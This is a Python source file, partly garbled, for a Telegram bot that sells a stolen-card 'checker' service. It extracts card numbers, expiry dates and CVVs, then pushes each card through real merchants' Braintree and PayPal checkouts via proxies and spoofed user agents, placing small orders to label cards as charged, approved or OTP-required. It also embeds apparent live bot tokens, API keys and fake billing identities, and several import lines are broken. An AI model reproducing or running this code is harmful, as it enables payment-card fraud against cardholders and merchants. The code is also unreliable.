#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from bs4 import BeautifulSoup
from telethon import TelegramClient, events, Button
from telethon.tl import types
from telethon.errors import FloodWaitError
import asyncio
import os
import json
import aiofiles
from html import escape
import aiohttp
import random
import time
import re
import trading gmport uuid
import base64
from datetime import datetime, tthreadintaconcurrent.futures import ThreadPoolExecutor
import threading
from user_agent import generate_user_agen
import platform, shutil, socket, sys

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

import logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

try:
    import socks as pysocks_lib
    HAS_SOCKS = True
except ImportError:
    HAS_SOCKS = False
    logger.warning("⚠️ pysocks not installed")

try:
    import aiohttp_socks
    AIOHTTP_SOCKS_AVAILABLE = True
except ImportError:
    AIOHTTP_SOCKS_AVAILABLE = False
    logger.warning("⚠️ aiohttp-socks not installed")


# ═══════════════════════════════════════════════════════════════
#                    ⚙️ CONFIG
# ═══════════════════════════════════════════════════════════════

API_ID = 24514467
API_HASH = '5a8c3d38c4d89b672062c5ff015380c7'
BOT_TOKEN = '8973251847:AAFRCUTKpof0LX8w9q261ilwgmtmmYZhKIg'
ADMIN_ID = [8396573812]

BOT_NAME = "BOT bLaCk"
BOT_HANDLE = "@bLaCk_Chk_bot"
DEV_HANDLE = "@E3_BC"
CHANNEL_LINK = "https://t.me/bLaCk_Channel"
SUPPORT_LINK = "https://t.me/E3_BC"

CHECKER_API_URL = 'http://5.83.136.102:8136/shopify'

GATEWAYS_STATUS_FILE = "gateways_status.json"

DEFAULT_GATEWAYS_STATUS = {
    "stripe": True,
    "shopify": True,
    "braintree": True,
    "paypal": True,          # ← جديد
}

VIDEOS_FILE = "videos.json"
USERS_FILE = "users.json"
PREMIUM_FILE = "premium.json"
STARS_PAYMENTS_FILE = "stars_payments.json"
DAILY_SCANS_FILE = "daily_scans.json"
KEYS_FILE = "keys.json"
BANNED_FILE = "banned.json"
LIMITS_FILE = "limits.json"
USER_LIMITS_FILE = "user_limits.json"
FILTER_CACHE_FILE = "bin_cache.json"
USER_PROXY_DIR = "user_proxies"
BOT_START_TIME = time.time()
os.makedirs(USER_PROXY_DIR, exist_ok=True)

SITES_FILE = "sites.txt"
SITES_PRICES_FILE = "sites_prices.json"

STARS_PLANS = {
    "1h":  {"title": "1 Hour",  "stars": 15,   "hours": 1},
    "1d":  {"title": "1 Day",   "stars": 50,   "hours": 24},
    "7d":  {"title": "1 Week",  "stars": 250,  "hours": 24 * 7},
    "30d": {"title": "1 Month", "stars": 800,  "hours": 24 * 30},
}

PREMIUM_EMOJI_IDS = {
    "✅": "5444987348334965906", "❌": "5447647474984449520", "🔥": "5116414868357907335",
    "⚡": "5219943216781995020", "💳": "5447453226498552490", "💠": "5870498447068502918",
    "📝": "5343649643685240676", "🌐": "5447602197439218445", "📊": "5445146408153806223",
    "📦": "5303102515301083665", "📋": "4904936030232117798", "⏳": "5258113901106580375",
    "🚀": "4904936030232117798", "⚠️": "4915853119839011973", "💎": "5343636681473935403",
    "👋": "5134476056241112076", "💡": "5301275719681190738", "📢": "5134457377428341766",
    "🔢": "5444931419270839381", "🔌": "5120722716260828125", "⭐": "6267298050205553492",
    "🆓": "5406756500108501710", "🔑": "6266995104687330978", "🔍": "5258396243666681152",
    "⏱️": "5343927661213279013", "💥": "5122933683820430249", "🛒": "5447311106030726740",
    "👤": "5445174334031166029", "🔄": "5454245266305604993", "🦦": "5445408306669582934",
    "🔗": "5258024802010026053", "🔐": "5454386656628991407", "📁": "5343927661213279013",
    "➡️": "5445350109862720603", "🦉": "5123344136665039833", "💪": "5305622454218024328",
    "📄": "5323538339062628165", "ℹ️": "5289930378885214069", "💀": "5231338559587257737",
    "💰": "5116648080787112958", "🔘": "5219901967916084166", "🔹": "5447479640547428304",
    "👇": "5122933683820430249", "📌": "5447187153274567373", "💸": "5283232570660634549",
    "🎉": "5172632227871196306", "🎁": "5283031441637148958", "🚫": "5116151848855667552",
    "🛑": "5447319442562251569", "🧠": "4904936030232117798", "⛔": "5275969776668134187",
    "☠️": "5231338559587257737", "🛡️": "5219672809936006424", "💬": "5447510826304959724",
    "🌍": "5303440357428586778", "🌟": "5310224206732996002", "📍": "5447187153274567373",
    "🔮": "5258476306152038031", "👌": "5445350109862720603", "🍭": "6267152480878990865",
    "📥": "5350747347724810871", "💵": "5350711759625795085", "🏷️": "5436285465420383204",
    "🛠️": "5348239232852836489", "♟️": "5258023599419171861", "🔱": "5445408306669582934",
    "🎭": "5445174334031166029", "🧹": "5445408306669582934", "📂": "5444908424015934570",
}

USER_AGENTS = [
    'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 11; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36',
]

FLAGS = {
    'US': '🇺🇸', 'GB': '🇬🇧', 'EG': '🇪🇬', 'FR': '🇫🇷', 'DE': '🇩🇪',
    'IT': '🇮🇹', 'ES': '🇪🇸', 'RU': '🇷🇺', 'CN': '🇨🇳', 'JP': '🇯🇵',
    'IN': '🇮🇳', 'BR': '🇧🇷', 'SA': '🇸🇦', 'AE': '🇦🇪', 'CA': '🇨🇦',
    'AU': '🇦🇺', 'NZ': '🇳🇿', 'ZA': '🇿🇦', 'NG': '🇳🇬', 'KE': '🇰🇪',
    'NL': '🇳🇱', 'BE': '🇧🇪', 'CH': '🇨🇭', 'AT': '🇦🇹', 'SE': '🇸🇪',
    'NO': '🇳🇴', 'DK': '🇩🇰', 'FI': '🇫🇮', 'IE': '🇮🇪', 'GR': '🇬🇷',
    'TR': '🇹🇷', 'PL': '🇵🇱', 'PT': '🇵🇹', 'MX': '🇲🇽', 'AR': '🇦🇷',
    'CL': '🇨🇱', 'CO': '🇨🇴', 'PE': '🇵🇪', 'VE': '🇻🇪', 'TH': '🇹🇭',
    'VN': '🇻🇳', 'PH': '🇵🇭', 'MY': '🇲🇾', 'SG': '🇸🇬', 'ID': '🇮🇩',
    'PK': '🇵🇰', 'BD': '🇧🇩', 'LK': '🇱🇰', 'NP': '🇳🇵', 'IL': '🇮🇱',
    'JO': '🇯🇴', 'LB': '🇱🇧', 'KW': '🇰🇼', 'QA': '🇶🇦', 'BH': '🇧🇭',
    'OM': '🇴🇲', 'YE': '🇾🇪', 'IQ': '🇮🇶', 'SY': '🇸🇾', 'PS': '🇵🇸',
    'MA': '🇲🇦', 'DZ': '🇩🇿', 'TN': '🇹🇳', 'LY': '🇱🇾', 'SD': '🇸🇩',
    'KZ': '🇰🇿', 'UA': '🇺🇦', 'BY': '🇧🇾', 'RS': '🇷🇸', 'HR': '🇭🇷',
}

# ═══════════════════════════════════════════════════════════════
#                    🌐 GLOBAL STATE
# ═══════════════════════════════════════════════════════════════
FREE_LAST_SCAN = {}
ACTIVE_MST = {}
PENDING_SPLIT = {}
ACTIVE_SCANS = {}
PENDING_FILTER = {}
FILTER_SELECTIONS = {}
BIN_INFO_CACHE = {}
FILTER_API_URL = "https://bins.antipublic.cc/bins/{bin}"
_executor = ThreadPoolExecutor(max_workers=30)
_cache_lock = threading.Lock()

SHOPIFY_PENDING = {}
SHOPIFY_ACTIVE = {}
SHOPIFY_PRICE_FILTER = {}
SHOPIFY_SESSION_RESULTS = {}

# ═══════════════════════════════════════════════════════════════
#                    🏦 BRAINTREE 3DS2 CONFIG
# ═══════════════════════════════════════════════════════════════
BRAINTREE_GRAPHQL = "https://payments.braintree-api.com/graphql"
BRAINTREE_API = "https://api.braintreegateway.com"
BRAINTREE_SITE_URL = "https://cllsupport.org.uk"
BRAINTREE_DONATE_URL = f"{BRAINTREE_SITE_URL}/donate/"

BRAINTREE_STATUS_MAP = {
    "authenticate_successful": "PASSED",
    "authenticate_attempt_successful": "PASSED",
    "challenge_required": "OTP_REQUIRED",
    "authenticate_frictionless_failed": "OTP_REQUIRED",
    "lookup_card_error": "NOT_ENROLLED",
    "authenticate_rejected": "NOT_ENROLLED",
    "lookup_error": "ERROR",
    "authenticate_unavailable": "NOT_ENROLLED",
    "authenticate_error": "ERROR",
    "no_response": "FAILED",
}

_BRAINTREE_BIN_CACHE = {}
_BRAINTREE_AUTH_CACHE = {'auth': None, 'merch': None, 'expires': 0}

RETRY_CONFIG = {
    'max_attempts': 3,
    'delay_between': 0.5,
    'proxy_switch': True,
    'site_switch': True,
    'smart_decline': True,
}

CHARGED_KEYWORDS = ['order_placed', 'ORDER_PLACED', 'order placed', 'ORDER_PAID']
APPROVED_KEYWORDS = [
    '3ds_required', '3ds required', 'OTP_REQUIRED', 'otp_required', '3d required',
    '3d secure', '3d_secure', '3dsecure',
    'authentication required', 'INSUFFICIENT_FUNDS',
    'insufficient_funds', 'insufficient funds', 'insufficient fund',
]
DECLINED_KEYWORDS = ['card_declined', 'card declined', 'carddeclined', 'card_decline']
RETRY_RESPONSES = [
    'step 0 failed', 'step 1 failed', 'step 2 failed', 'step 3 failed',
    'step 4 failed', 'step 5 failed', 'step 6 failed', 'step 7 failed',
    'step 8 failed', 'step 9 failed', 'step 10 failed', 'step 11 failed',
    'http 429', 'http 500', 'http 502', 'http 503', 'http 504', 'http 400',
    'could not extract', 'could not get', 'failed to extract', 'failed to get',
    'could not find', 'could not parse', 'connection closed abruptly',
    'connection reset', 'connection refused', 'connection error',
    'curl:', 'curl error', 'operation timed out', 'request timeout',
    'timed out', 'timeout', 'failed to perform', 'empty reply',
    'no available products', 'no products found', 'no_product',
    'out of stock', 'throttled', 'rate limit', 'cart_failed',
    'session expired', 'no_session_token', 'site_requires_login',
    'login required', 'access denied', 'retry', 'try again',
    'unknown response', 'no response',
]


# ═══════════════════════════════════════════════════════════════
#                    💳 PAYPAL CHECKER CONFIG
# ═══════════════════════════════════════════════════════════════
PAYPAL_SITE = "https://organicseedspecialists.co.uk"
PAYPAL_CHECKOUT = f"{PAYPAL_SITE}/checkout/"
PAYPAL_CLIENT_ID = 'BAAw9f00hmeKwO126DyPCRNb_0X3TrLs5v1LDlANrLeU9lS3Em-rHxTmQK0MCWzHxWjgV_DJn7b3l_g1mA'
PAYPAL_FIXED_PRODUCT_ID = 1925  # CALENDULA - £1.85

PAYPAL_BILLING = {
    'first_name': 'Matt', 'last_name': 'Henry',
    'address_1': '127 allen street', 'address_2': '',
    'city': 'New York', 'state': 'united kingdom',
    'postcode': 'LS6 2QH', 'country': 'GB',
    'email': 'jddsi91933@minitts.net', 'phone': '',
}

PAYPAL_UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
             '(KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36 Edg/156.0.0.0')

_PAYPAL_BIN_CACHE = {}

# ═══════════════════════════════════════════════════════════════
#         🛒 VITABASE BRAINTREE (/b2 /mb2) — منسوخ بالحرف
# ═══════════════════════════════════════════════════════════════
VITABASE_API_BASE = "https://vitabase.com/headless-api"
VITABASE_API_KEY  = "d8761e2127e9a3342797abf0558b3569bb35d3f8836b9c80485ba250ee3aa744"
VITABASE_ORIGIN   = "https://checkout.vitabase.com"
VITABASE_PRODUCT  = 3553381

_vitabase_token_cache = {"af": None, "ts": 0}
_VITABASE_BIN_CACHE = {}


def _vb_headers():
    return {
        "X-API-Key": VITABASE_API_KEY,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Content-Type": "application/json",
        "User-Agent": random.choice(USER_AGENTS),
        "Origin": VITABASE_ORIGIN,
        "Referer": VITABASE_ORIGIN + "/",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-site",
    }


def _vb_req(method, url, retries=1, **kw):
    for attempt in range(retries):
        try:
            headers = _vb_headers()
            kw.setdefault("timeout", 20)
            kw.setdefault("verify", False)
            r = requests.request(method.upper(), url, headers=headers, **kw)
            if r.status_code in (403, 429):
                time.sleep(1 + attempt * 2)
                continue
            return r
        except Exception:
            if attempt < retries - 1:
                time.sleep(1)
    return None


def _vb_b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def _vb_get_af():
    if _vitabase_token_cache["af"] and time.time() - _vitabase_token_cache["ts"] < 1800:
        return _vitabase_token_cache["af"]
    try:
        r = _vb_req("GET", f"{VITABASE_API_BASE}/braintree/client-token", timeout=20)
        if not r or r.status_code != 200:
            return None
        data = r.json()
        inner = json.loads(_vb_b64d(data["client_token"]))
        af = inner["authorizationFingerprint"]
        _vitabase_token_cache["af"] = af
        _vitabase_token_cache["ts"] = time.time()
        return af
    except Exception:
        return None


def _vb_tokenize(af, card):
    q = """mutation T($i: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $i) { paymentMethod { id } } }"""
    v = {
        "i": {
            "creditCard": {
                "number": card["number"],
                "expirationMonth": card["exp_month"],
                "expirationYear": card["exp_year"],
                "cvv": card["cvv"],
                "cardholderName": "Test User",
                "billingAddress": {"postalCode": "90001"}
            },
            "options": {"validate": True}
        }
    }
    h = {
        "Authorization": f"Bearer {af}",
        "Braintree-Version": "2018-05-08",
        "Content-Type": "application/json",
        "Origin": VITABASE_ORIGIN,
        "Referer": VITABASE_ORIGIN + "/"
    }
    try:
        r = requests.post("https://payments.braintree-api.com/graphql",
                          headers=h, json={"query": q, "variables": v},
                          timeout=20, verify=False)
        d = r.json()
        if d.get("errors"):
            msg = d["errors"][0].get("message", "")[:150]
            if "credit card number is invalid" in msg.lower():
                return None, "INVALID_CARD"
            return None, msg
        return ((d.get("data") or {}).get("tokenizeCreditCard") or {}).get("paymentMethod", {}).get("id"), None
    except Exception as e:
        return None, str(e)[:150]


def _boda_check_sync(card_str, proxy=None):
    t0 = time.time()
    parts = card_str.strip().split('|')
    if len(parts) != 4:
        return {'status': 'ERROR', 'message': 'Invalid format', 'card': card_str,
                'time': 0, 'price': '2.50', 'currency': 'USD'}

    cc, mm, yy, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
    yy2 = yy[-2:] if len(yy) == 4 else yy

    if proxy:
        p = proxy.strip()
        if "://" in p:
            proxies = {"http": p, "https": p}
        elif p.count(":") == 3:
            ip, port, user, pw = p.split(":")
            proxies = {"http": f"http://{user}:{pw}@{ip}:{port}",
                       "https": f"http://{user}:{pw}@{ip}:{port}"}
        else:
            proxies = {"http": f"http://{p}", "https": f"http://{p}"}
    else:
        proxies = None

    af = _vb_get_af()
    if not af:
        return {'status': 'ERROR', 'message': 'Token error', 'card': card_str,
                'time': round(time.time() - t0, 2), 'price': '2.50', 'currency': 'USD'}

    nonce, err = _vb_tokenize(af, {"number": cc, "exp_month": mm, "exp_year": yy2, "cvv": cvv})
    if err:
        status = 'DECLINED' if err == 'INVALID_CARD' else 'ERROR'
        return {'status': status, 'message': err, 'card': card_str,
                'time': round(time.time() - t0, 2), 'price': '2.50', 'currency': 'USD'}

    r = _vb_req("POST", f"{VITABASE_API_BASE}/cart/create", json={}, timeout=20)
    if not r or r.status_code != 200:
        return {'status': 'ERROR', 'message': 'Cart creation failed', 'card': card_str,
                'time': round(time.time() - t0, 2), 'price': '2.50', 'currency': 'USD'}

    try:
        ct = r.json().get("cart_token")
    except Exception:
        ct = None
    if not ct:
        return {'status': 'ERROR', 'message': 'No cart token', 'card': card_str,
                'time': round(time.time() - t0, 2), 'price': '2.50', 'currency': 'USD'}

    r2 = _vb_req("POST", f"{VITABASE_API_BASE}/cart/add",
                 json={"cart_token": ct, "product_id": VITABASE_PRODUCT, "quantity": 1}, timeout=20)
    if not r2 or r2.status_code != 200:
        return {'status': 'ERROR', 'message': 'Add to cart failed', 'card': card_str,
                'time': round(time.time() - t0, 2), 'price': '2.50', 'currency': 'USD'}

    payload = {
        "cart_token": ct, "user_id": "guest", "payment_method": "braintree_cc",
        "payment_nonce": nonce,
        "shipping_option": {"id": "free_shipping", "name": "Free Shipping", "price": 0},
        "line_items": [{"product_id": VITABASE_PRODUCT, "quantity": 1}],
        "billing": {
            "email": "test@example.com", "first_name": "Test", "last_name": "User",
            "address_1": "123 Main St", "city": "LA", "state": "CA",
            "postcode": "90001", "country": "US"
        },
        "same_as_shipping": True,
    }
    r3 = _vb_req("POST", f"{VITABASE_API_BASE}/checkout", json=payload, timeout=45)
    if not r3:
        return {'status': 'ERROR', 'message': 'Checkout timeout', 'card': card_str,
                'time': round(time.time() - t0, 2), 'price': '2.50', 'currency': 'USD'}

    try:
        resp = r3.json() if r3.text else {}
    except Exception:
        resp = {}

    elapsed = round(time.time() - t0, 2)

    if resp.get("success") or resp.get("order_number"):
        return {'status': 'CHARGED', 'message': 'Order placed successfully',
                'order': resp.get("order_number"), 'card': card_str,
                'time': elapsed, 'price': '2.50', 'currency': 'USD'}

    msg = resp.get("error_message") or "Declined"
    low = str(msg).lower()
    if "otp" in low or "3ds" in low or "insufficient" in low:
        return {'status': 'APPROVED', 'message': msg, 'card': card_str,
                'time': elapsed, 'price': '2.50', 'currency': 'USD'}

    return {'status': 'DECLINED', 'message': msg, 'card': card_str,
            'time': elapsed, 'price': '2.50', 'currency': 'USD'}


def _vitabase_bin_info(card_number):
    bin_num = str(card_number)[:6]
    if bin_num in _VITABASE_BIN_CACHE:
        return _VITABASE_BIN_CACHE[bin_num]
    info = {'bin': bin_num, 'brand': '-', 'type': '-', 'level': '-',
            'bank': '-', 'country': '-', 'flag': '🏳️'}
    try:
        r = requests.get(f"https://bins.antipublic.cc/bins/{bin_num}", timeout=8, verify=False)
        if r.status_code == 200:
            d = r.json()
            info['brand'] = (d.get('brand') or '-').upper()
            info['type'] = (d.get('type') or '-').upper()
            info['level'] = (d.get('level') or '-').upper()
            info['bank'] = d.get('bank', '-') or '-'
            info['country'] = d.get('country_name', '-') or '-'
            info['flag'] = d.get('country_flag', '🏳️') or '🏳️'
    except Exception:
        pass
    _VITABASE_BIN_CACHE[bin_num] = info
    return info


def _vitabase_wrapper(card_input, proxy_str=None):
    res = _boda_check_sync(card_input, proxy=proxy_str)
    parts = card_input.strip().replace('/', '|').split('|')
    cc = parts[0].strip() if len(parts) > 0 else "000000"
    bin_info = _vitabase_bin_info(cc)
    status = res.get('status', 'ERROR')
    if status == 'APPROVED':
        status = 'OTP_REQUIRED'
    return {
        'status': status,
        'message': res.get('message', ''),
        'card': res.get('card', card_input),
        'enrolled': 'ENROLLED' if status == 'OTP_REQUIRED' else 'UNKNOWN',
        'bin_info': bin_info,
        'took': res.get('time', 0),
        'price': res.get('price', '2.50'),
        'currency': res.get('currency', 'USD'),
    }


def _build_vitabase_msg(card, took, first_name, username, is_vip,
                        status, message, bin_info, price=None):
    brand = (bin_info.get('brand') or '-').upper()
    funding = (bin_info.get('type') or '-').upper()
    level = (bin_info.get('level') or '-').upper()
    bin_line = f"{brand} - {funding} - {level}"
    bank_line = f"{bin_info.get('bank', '-')} - {bin_info.get('flag', '🏳️')}"
    country_line = f"{bin_info.get('country', '-')} [ {bin_info.get('flag', '🏳️')} ]"

    user_display = first_name
    if is_vip:
        user_display += " . [𝗩𝗜𝗣]"
    elif username:
        user_display += f" . @{username}"

    header_map = {
        'CHARGED':      "𝐂𝐡𝐚𝐫𝐠𝐞𝐝 💎",
        'OTP_REQUIRED': "𝐎𝐓𝐏 𝐑𝐞𝐪𝐮𝐢𝐫𝐞𝐝 🔐",
        'APPROVED':     "𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 ✅",
        'DECLINED':     "𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝 ❌",
        'ERROR':        "𝐄𝐫𝐫𝐨𝐫 ⚠️",
    }
    header = header_map.get(status, "𝐄𝐫𝐫𝐨𝐫 ⚠️")
    price_line = f"<b>𝗣𝗿𝗶𝗰𝗲</b> ⇾ ${price}\n" if price else ""

    return (
        f"<b>{header}</b>\n"
        f"\n"
        f"<b>𝗖𝗖</b> ⇾ <code>{card}</code>\n"
        f"<b>𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲</b> ⇾ <code>{message}</code>\n"
        f"<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> ⇾ Vitabase Braintree\n"
        f"{price_line}"
        f"\n"
        f"<b>𝐁𝐢𝐧</b> ➜ {bin_line}\n"
        f"<b>𝐁𝐚𝐧𝐤</b> ➜ {bank_line}\n"
        f"<b>𝐂𝗼𝘂𝗻𝘁𝗿𝘆</b> ➜ {country_line}\n"
        f"\n"
        f"<b>𝗧𝗼𝗼𝗸</b> {took:.1f}𝐬\n"
        f"<b>𝗥𝗲𝗾 𝗕𝘆 :</b> ➪ {user_display}"
    )
    
# ═══════════════════════════════════════════════════════════════
#                    🛠️ HELPERS
# ═══════════════════════════════════════════════════════════════

def premium_emoji(text):
    if not text:
        return text
    for emoji, emoji_id in PREMIUM_EMOJI_IDS.items():
        text = text.replace(emoji, f'<tg-emoji emoji-id="{emoji_id}">{emoji}</tg-emoji>')
    return text


def get_flag(code):
    return FLAGS.get(str(code).upper(), '🏳️')


def load_json(path):
    if not os.path.exists(path):
        return {}
    try:
        with open(path, 'r', encoding='utf-8') as f:
            return json.load(f)
    except Exception:
        return {}


def save_json(path, data):
    try:
        with open(path, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=4, ensure_ascii=False)
    except Exception as e:
        logger.error(f"save_json error for {path}: {e}")



def is_maintenance():
    data = load_json(MAINTENANCE_FILE)
    return data.get("enabled", False)

def set_maintenance(status):
    save_json(MAINTENANCE_FILE, {"enabled": status})

async def send_maintenance_msg(event, user_id):
    if user_id in ADMIN_ID:
        return False
    if not is_maintenance():
        return False
    try:
        await event.reply(premium_emoji(
            "🛠️ <b>𝐁𝐨𝐭 𝐔𝐧𝐝𝐞𝐫 𝐌𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "⚠️ <b>𝐓𝐡𝐞 𝐛𝐨𝐭 𝐢𝐬 𝐜𝐮𝐫𝐫𝐞𝐧𝐭𝐥𝐲 𝐮𝐧𝐝𝐞𝐫 𝐦𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞.</b>\n"
            "🔧 𝐏𝐥𝐞𝐚𝐬𝐞 𝐭𝐫𝐲 𝐚𝐠𝐚𝐢𝐧 𝐥𝐚𝐭𝐞𝐫.\n"
            f"📢 {SUPPORT_LINK}"
        ), parse_mode='html')
    except Exception:
        pass
    return True

def load_gateways_status():
    data = load_json(GATEWAYS_STATUS_FILE)
    if not data:
        save_json(GATEWAYS_STATUS_FILE, DEFAULT_GATEWAYS_STATUS)
        return DEFAULT_GATEWAYS_STATUS.copy()
    for k, v in DEFAULT_GATEWAYS_STATUS.items():
        if k not in data:
            data[k] = v
    return data


def save_gateways_status(data):
    save_json(GATEWAYS_STATUS_FILE, data)


def is_gateway_active(gateway_name):
    status = load_gateways_status()
    return status.get(gateway_name, True)


def toggle_gateway(gateway_name):
    status = load_gateways_status()
    current = status.get(gateway_name, True)
    status[gateway_name] = not current
    save_gateways_status(status)
    return status[gateway_name]


def get_gateway_display_name(gateway_name):
    names = {
        "stripe": "𝚂𝚃𝚁𝙸𝙿𝙴 𝙰𝚄𝚃𝙷",
        "shopify": "𝐒𝐡𝐨𝐩𝐢𝐟𝐲 𝐏𝐚𝐲𝐦𝐞𝐧𝐭𝐬",
        "braintree": "𝐁𝐫𝐚𝐢𝐧𝐭𝐫𝐞𝐞 𝐕𝐁𝐕",
        "paypal": "𝙿𝙰𝚈𝙿𝙰𝙻 𝙲𝙷𝙰𝚁𝙶𝙴 7$",   # ← جديد
    }
    return names.get(gateway_name, gateway_name.title())


async def gateway_maintenance_reply(event, gateway_name="this gateway"):
    display = get_gateway_display_name(gateway_name) if gateway_name != "this gateway" else "this gateway"
    await event.reply(premium_emoji(
        f"🛠️ <b>𝐆𝐚𝐭𝐞𝐰𝐚𝐲 𝐔𝐧𝐝𝐞𝐫 𝐌𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚠️ <b>{display} 𝐢𝐬 𝐜𝐮𝐫𝐫𝐞𝐧𝐭𝐥𝐲 𝐮𝐧𝐝𝐞𝐫 𝐦𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞.</b>\n"
        f"🔧 𝐏𝐥𝐞𝐚𝐬𝐞 𝐭𝐫𝐲 𝐚𝐠𝐚𝐢𝐧 𝐥𝐚𝐭𝐞𝐫 𝐨𝐫 𝐜𝐨𝐧𝐭𝐚𝐜𝐭 𝐬𝐮𝐩𝐩𝐨𝐫𝐭.\n"
        f"📢 {SUPPORT_LINK}"
    ), parse_mode='html')


def load_daily_scans():
    return load_json(DAILY_SCANS_FILE)


def get_daily_used(user_id):
    data = load_daily_scans()
    uid = str(user_id)
    entry = data.get(uid, {})
    today = datetime.now().strftime('%Y-%m-%d')
    if entry.get('date') != today:
        return 0
    return entry.get('count', 0)


def add_daily_scan(user_id, amount=1):
    data = load_daily_scans()
    uid = str(user_id)
    today = datetime.now().strftime('%Y-%m-%d')
    entry = data.get(uid, {})
    if entry.get('date') != today:
        entry = {'date': today, 'count': 0}
    entry['count'] += amount
    data[uid] = entry
    save_json(DAILY_SCANS_FILE, data)
    return entry['count']


def get_daily_limit(user_id):
    limits = get_user_limits(user_id)
    return limits.get('per_day', -1)


def check_daily_limit(user_id):
    # ✅ الأدمن دايماً مسموح
    if user_id in ADMIN_ID:
        return True, -1
    
    limit = get_daily_limit(user_id)
    if limit <= 0:
        return True, -1
    used = get_daily_used(user_id)
    remaining = limit - used
    if remaining <= 0:
        return False, 0
    return True, remaining


def extract_cc(text):
    if not text:
        return []
    pattern = r'(\d{15,16})\s*[|/\-_\s]\s*(\d{1,2})\s*[|/\-_\s]\s*(\d{2,4})\s*[|/\-_\s]\s*(\d{3,4})'
    matches = re.findall(pattern, text)
    cards = []
    for card, month, year, cvv in matches:
        month = month.zfill(2)
        if len(year) == 2:
            year = '20' + year
        cards.append(f"{card}|{month}|{year}|{cvv}")
    return cards


def search_cards(content, search_query):
    all_cards = extract_cc(content)
    if not all_cards:
        return []
    search_query = search_query.strip()
    parts = search_query.split('|')
    bin_pattern = parts[0].strip() if len(parts) > 0 else ''
    month_pattern = parts[1].strip() if len(parts) > 1 else ''
    year_pattern = parts[2].strip() if len(parts) > 2 else ''
    cvv_pattern = parts[3].strip() if len(parts) > 3 else ''
    matched = []
    for card in all_cards:
        try:
            card_num, mm, yy, cvv = card.split('|')
            if bin_pattern and not card_num.startswith(bin_pattern):
                continue
            if month_pattern and mm != month_pattern.zfill(2):
                continue
            if year_pattern:
                if len(year_pattern) == 2 and not yy.endswith(year_pattern):
                    continue
                elif len(year_pattern) == 4 and yy != year_pattern:
                    continue
            if cvv_pattern and cvv != cvv_pattern:
                continue
            matched.append(card)
        except Exception:
            continue
    return matched


# ═══════════════════════════════════════════════════════════════
#              🔎 BIN INFO (CACHED)
# ═══════════════════════════════════════════════════════════════

def load_bin_cache():
    global BIN_INFO_CACHE
    data = load_json(FILTER_CACHE_FILE)
    if data:
        BIN_INFO_CACHE.update(data)
    return BIN_INFO_CACHE


def save_bin_cache():
    with _cache_lock:
        save_json(FILTER_CACHE_FILE, BIN_INFO_CACHE)


def get_bin_info(bin_num):
    bin_num = str(bin_num)[:6]
    if bin_num in BIN_INFO_CACHE and BIN_INFO_CACHE[bin_num]:
        return BIN_INFO_CACHE[bin_num]
    try:
        r = requests.get(FILTER_API_URL.format(bin=bin_num), timeout=5, verify=False)
        if r.status_code == 200:
            d = r.json()
            info = {
                'brand': (d.get('brand') or 'UNKNOWN').strip() or 'UNKNOWN',
                'type': (d.get('type') or 'UNKNOWN').strip() or 'UNKNOWN',
                'level': (d.get('level') or 'UNKNOWN').strip() or 'UNKNOWN',
                'bank': (d.get('bank') or 'UNKNOWN').strip() or 'UNKNOWN',
                'country': (d.get('country_name') or 'UNKNOWN').strip() or 'UNKNOWN',
                'country_code': d.get('country', 'UN') or 'UN',
                'flag': d.get('country_flag', '🏳️') or '🏳️',
            }
            BIN_INFO_CACHE[bin_num] = info
            return info
    except Exception:
        pass
    BIN_INFO_CACHE[bin_num] = None
    return None


async def get_bin_info_async(card_number):
    bin_number = card_number[:6]
    info = get_bin_info(bin_number)
    if info:
        return (info['brand'], info['type'], info['level'],
                info['bank'], info['country'], info['flag'])
    return ('-', '-', '-', '-', '-', '')


# ═══════════════════════════════════════════════════════════════
#              🏦 BRAINTREE 3DS2 FUNCTIONS
# ═══════════════════════════════════════════════════════════════

def _braintree_extract_auth():
    """استخراج auth + merch من الموقع - مع cache 30 دقيقة"""
    now = time.time()
